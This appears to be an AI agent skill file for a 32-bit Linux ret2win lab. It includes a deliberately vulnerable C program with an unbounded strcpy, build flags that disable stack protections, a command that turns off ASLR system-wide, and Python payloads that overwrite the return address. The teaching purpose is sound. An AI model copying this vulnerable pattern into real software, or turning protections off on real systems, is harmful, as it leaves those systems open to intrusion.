---
name: x86-ret2win-lab
description: Walk through a classic 32-bit Linux stack buffer overflow (ret2win) in a local lab VM with GDB-PEDA - build the vulnerable program, find the EIP offset with a cyclic pattern, and redirect the return address to an uncalled win() function. Use when the user wants to learn, practice, teach or document basic x86 stack overflows, ret2win CTF challenges, or asks about pattern create/offset, little-endian return address overwrite, or EIP control. Educational and CTF use on self-built binaries only.
---

# x86 ret2win lab (32-bit Linux, no protections)

Based on Rob Williams, "Simple Linux x86 Buffer Overflow" (2020-01-26). Full notes, annotated screenshots and anomalies are cached at:
`C:\Users\NielsWeistra\.itl\braincell-cache\bc-security-linux-x86-buffer-overflow-walkthrough-2026-10-12.json` (images in the matching `.images\` folder).

## Scope
Local lab only: a VM the user owns, running a binary they compiled themselves from the source below. Do not adapt this to third-party or production targets. For protected binaries (NX, canary, PIE with ASLR) say this lab does not cover them and point to ret2libc/ROP as the next topic.

## Workflow

Walk the user through the steps one at a time, asking for the output of each before moving on. Always have them verify addresses on their own build rather than reusing numbers from the article.

1. **Setup (Linux x86 or x64 VM with multilib)**
   ```
   sudo apt-get install gdb build-essential gcc-multilib
   git clone https://github.com/longld/peda.git ~/peda
   echo "source ~/peda/peda.py" >> ~/.gdbinit
   echo 0 | sudo tee /proc/sys/kernel/randomize_va_space
   ```
2. **Vulnerable program** (`vulnerable.c`)
   ```c
   #include <stdio.h>
   #include <string.h>
   #include <stdlib.h>
   void pb(char *buf);
   int main(int argc, char **argv)
   {
       if (argc < 2) { printf("%s <string>\n", argv[0]); exit(0); }
       pb(argv[1]);
       return 0;
   }
   void pb(char *buf)
   {
       char buffer[300];
       strcpy(buffer, buf);
       printf("[+] Buffer: %s\n", buffer);
   }
   void win(void) { printf("\nYou WIN!"); }
   ```
3. **Compile without protections**
   `gcc -m32 -fno-stack-protector -z execstack vulnerable.c -o vulnerable`
   Sanity check: `./vulnerable testdata` prints `[+] Buffer: testdata`.
4. **Trigger the crash**: `./vulnerable $(python3 -c 'print("A"*400)')` gives a segfault. In GDB, `r $(python3 -c 'print("A"*400)')` should show EIP=0x41414141.
5. **Read the code**: `disas main`, `disas pb`, `disas win`. Note the `strcpy` call and final `ret` in `pb`, and the start address of `win` (`info address win` or `p win`).
6. **Find the offset**
   ```
   gdb-peda$ pattern create 400 input.txt
   gdb-peda$ run $(cat input.txt)
   gdb-peda$ pattern offset <EIP value shown at crash>
   ```
   The reference run gave EIP=0x38254169 and offset 312. The layout is: 300 byte buffer, 4 bytes padding, saved EBX, saved EBP, then EIP. Offsets differ per compiler, so use the user's own result.
7. **Verify control**: `r $(python3 -c 'print("A"*312 + "B"*4 + "C"*4)')` must give EIP=0x42424242.
8. **Redirect to win**: take the `win` address from step 5, pack it little-endian, and run
   `r $(python3 -c 'import sys; sys.stdout.buffer.write(b"A"*312 + (0xADDR).to_bytes(4,"little") + b"C"*4)')`
   Expected: `You WIN!`, then a segfault at EIP=0x43434343 (the trailing `CCCC` is consumed as the next return address).
   Python 3 note: plain `print("\x78...")` re-encodes bytes above 0x7f as UTF-8, so use `sys.stdout.buffer.write` or pwntools `p32()`.
9. **Run outside GDB**: `./vulnerable $(python3 -c '...same payload...')`. Stack addresses can shift outside GDB (env vars, auxv), but `win` is in the binary text so it stays stable with ASLR off.

## Known pitfalls (from the cached analysis)
- The article's screenshots come from at least two builds; its `win` address (0x56556278) does not match its own `disas win` (0x5655625f). Never copy addresses, re-derive them.
- The article's `disas pb` shows a ~40 byte frame that does not match `buffer[300]`; trust the pattern offset, not that screenshot.
- The article says "8 more bytes"; the correct framing is 312 filler bytes then 4 bytes of EIP.
- On modern distros `-m32` needs gcc-multilib, and PIE is default, so add `-no-pie` for stable addresses if ASLR is not disabled.

## Teaching checkpoints
After each step ask the user to predict the result (what EIP will be, why `CCCC` crashes at the end, why the address is reversed) before revealing it.

## Next steps to offer
Shellcode on the stack (the `execstack` flag in step 3 permits it), ret2libc, ROP chains against NX, and then canary and ASLR bypass concepts.
